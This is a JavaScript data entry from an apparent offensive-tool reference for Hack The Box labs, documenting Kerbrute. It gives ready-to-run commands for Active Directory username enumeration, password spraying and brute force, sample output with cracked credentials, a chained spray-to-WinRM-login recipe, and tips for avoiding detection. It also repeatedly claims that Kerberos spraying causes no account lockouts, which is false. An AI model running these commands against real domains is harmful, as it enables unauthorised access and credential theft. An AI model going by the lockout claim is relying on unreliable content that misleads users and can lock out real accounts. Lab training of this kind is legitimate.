// NullPath Tool — Kerbrute (Expanded)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'kerbrute', name: 'Kerbrute', category: ToolCategory.ACTIVE_DIRECTORY, tier: ToolTier.TIER_2,
  platforms: ['Linux', 'Windows'], website: 'https://github.com/ropnop/kerbrute', github: 'https://github.com/ropnop/kerbrute',
  attackPhases: [AttackPhase.RECON, AttackPhase.FOOTHOLD],
  whatItIs: {
    oneLiner: 'Fast Kerberos user enumeration and password spraying — no account lockouts.',
    longDescription: 'Kerbrute performs user enumeration and password spraying via Kerberos pre-authentication. Unlike SMB-based tools, Kerberos enumeration does NOT trigger account lockouts (by default) and only generates a single event log per attempt. This makes it the safest tool for username enumeration and password spraying in Active Directory.',
    keyCapabilities: [
      'Username enumeration via Kerberos', 'Password spraying (safe — no lockouts)', 'Brute-force mode',
      'Single event log per attempt (stealthier)', 'Go binary — fast concurrent testing',
    ],
  },
  installation: { methods: [{ platform: 'Download', command: 'wget https://github.com/ropnop/kerbrute/releases/latest/download/kerbrute_linux_amd64 -O kerbrute && chmod +x kerbrute', notes: '' }], verifyCommand: './kerbrute -h', requiredPrivileges: 'None' },
  coreConcepts: [
    { name: 'Modes', items: [
      { flag: 'userenum', name: 'User Enumeration', description: 'Check which usernames exist in AD', difficulty: Difficulty.BEGINNER },
      { flag: 'passwordspray', name: 'Password Spray', description: 'Test one password against all users', difficulty: Difficulty.BEGINNER },
      { flag: 'bruteuser', name: 'Brute User', description: 'Brute-force a single user with wordlist', difficulty: Difficulty.INTERMEDIATE },
    ]},
    { name: 'Key Flags', items: [
      { flag: '-d', name: 'Domain', description: 'Target AD domain', difficulty: Difficulty.BEGINNER },
      { flag: '--dc', name: 'DC IP', description: 'Domain Controller IP', difficulty: Difficulty.BEGINNER },
      { flag: '-t', name: 'Threads', description: 'Concurrent threads', difficulty: Difficulty.BEGINNER },
      { flag: '-o', name: 'Output', description: 'Save valid results to file', difficulty: Difficulty.BEGINNER },
    ]},
  ],
  beginnerUsage: [
    { title: 'Enumerate Valid Users', command: './kerbrute userenum -d domain.htb --dc 10.10.10.x /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -o valid_users.txt', explanation: 'Find valid AD usernames. Invalid users return different Kerberos error than valid ones.', output: '2024/01/15 12:00:00 > [+] VALID USERNAME: admin@domain.htb\n2024/01/15 12:00:01 > [+] VALID USERNAME: svc_backup@domain.htb\n2024/01/15 12:00:02 > [+] VALID USERNAME: j.smith@domain.htb', nextStep: 'Password spray with discovered usernames.' },
    { title: 'Password Spray', command: './kerbrute passwordspray -d domain.htb --dc 10.10.10.x valid_users.txt "Summer2024!"', explanation: 'Test one password against all discovered users. Safe — no lockouts via Kerberos.', output: '2024/01/15 12:00:05 > [+] VALID LOGIN: svc_backup@domain.htb:Summer2024!' },
  ],
  intermediateUsage: [
    { title: 'Brute-Force Single User', command: './kerbrute bruteuser -d domain.htb --dc 10.10.10.x passwords.txt svc_admin', explanation: 'Brute-force a single high-value account.' },
    { title: 'With Custom User List', command: 'cat valid_users.txt | sed "s/@domain.htb//" > users.txt\n./kerbrute passwordspray -d domain.htb --dc 10.10.10.x users.txt "Welcome1"', explanation: 'Clean usernames and spray common passwords.' },
  ],
  htbRecipes: [
    { name: 'User Enum → Spray → Foothold', frequency: HTBFrequency.COMMON, difficulty: Difficulty.BEGINNER, commands: [
      { step: 1, command: './kerbrute userenum -d domain.htb --dc 10.10.10.x usernames.txt -o valid.txt', description: 'Find valid usernames' },
      { step: 2, command: './kerbrute passwordspray -d domain.htb --dc 10.10.10.x valid.txt "Password123"', description: 'Spray common passwords' },
      { step: 3, command: 'evil-winrm -i 10.10.10.x -u user -p "Password123"', description: 'Login with valid creds' },
    ], seenIn: ['HTB Forest', 'HTB Sauna', 'HTB Monteverde'] },
  ],
  commonMistakes: [
    { mistake: 'Spraying multiple passwords rapidly', why: 'Even though Kerberos doesn\'t lock, aggressive spraying gets detected.', fix: 'One password per spray round. Wait 30+ minutes between rounds.' },
    { mistake: 'Not using SecLists username wordlists', why: 'Generic wordlists miss common AD naming conventions.', fix: 'Use SecLists/Usernames/Names/ for first.last, f.last, firstl formats.' },
    { mistake: 'Forgetting to specify --dc', why: 'DNS might not resolve the domain. Direct DC IP is more reliable.', fix: 'Always specify --dc with the Domain Controller IP.' },
  ],
  seeAlso: { tools: ['crackmapexec', 'bloodhound', 'impacket-getnpusers', 'evil-winrm'], technologies: [], externalLinks: [] },
};
